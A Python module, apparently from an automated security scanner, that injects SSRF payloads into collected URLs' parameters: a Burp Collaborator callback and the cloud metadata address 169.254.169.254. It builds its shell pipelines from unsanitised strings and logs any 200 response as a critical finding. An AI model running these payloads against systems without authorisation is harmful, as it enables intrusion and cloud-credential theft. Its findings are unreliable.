"""SSRF detection module."""
import shutil
from datetime import datetime
from core.executor import run_command, get_queue


async def run_ssrf(domain: str, scan_id: str, project_id: str, db, config: dict) -> list:
    q = get_queue(scan_id)
    findings = []
    tool_paths = config.get("tool_paths", {})
    timeout = config.get("scan_timeout", 300)
    api_keys = config.get("api_keys", {})

    alive_file = f"/tmp/{scan_id}_alive.txt"
    urls_file = f"/tmp/{scan_id}_urls.txt"
    ssrf_file = f"/tmp/{scan_id}_ssrf.txt"
    ssrf2_file = f"/tmp/{scan_id}_ssrf2.txt"

    gf = tool_paths.get("gf", "gf")
    httpx = tool_paths.get("httpx", "httpx")
    gau = tool_paths.get("gau", "gau")
    qsreplace = tool_paths.get("qsreplace", "qsreplace")
    burp_collab = api_keys.get("burp_collaborator", "")

    # Collect URLs from alive hosts
    if shutil.which(gau):
        await q.put({"line": "[SSRF] Collecting URLs from alive hosts...", "scan_id": scan_id})
        await run_command(f"cat {alive_file} | {gau} | anew {urls_file}", scan_id, project_id, db, timeout)

    # SSRF via burp collaborator
    if shutil.which(gf) and burp_collab:
        await q.put({"line": "[SSRF] Testing with Burp Collaborator...", "scan_id": scan_id})
        await run_command(
            f"cat {urls_file} | {gf} ssrf | qsreplace 'https://{burp_collab}' | {httpx} -silent | anew {ssrf_file}",
            scan_id, project_id, db, timeout
        )
    else:
        await q.put({"line": "[SKIP] gf or burp_collaborator not configured", "scan_id": scan_id})

    # SSRF via metadata endpoint
    if shutil.which(gau):
        await q.put({"line": "[SSRF] Testing metadata endpoint...", "scan_id": scan_id})
        await run_command(
            f"cat {urls_file} | {gf} ssrf | qsreplace 'http://169.254.169.254' | {httpx} -silent -mc 200 | anew {ssrf2_file}",
            scan_id, project_id, db, timeout
        )
    else:
        await q.put({"line": "[SKIP] gau not found", "scan_id": scan_id})

    # Parse results
    for fpath in [ssrf_file, ssrf2_file]:
        try:
            with open(fpath, "r") as f:
                for line in f:
                    url = line.strip()
                    if not url:
                        continue
                    doc = {
                        "project_id": project_id,
                        "scan_id": scan_id,
                        "type": "ssrf",
                        "url": url,
                        "severity": "critical",
                        "detail": f"SSRF detected: {url}",
                        "tool": "ssrf",
                        "found_at": datetime.utcnow()
                    }
                    await db.findings.insert_one(doc)
                    findings.append(doc)
        except FileNotFoundError:
            pass

    await q.put({"line": f"[SSRF] Complete — {len(findings)} findings", "scan_id": scan_id})
    return findings
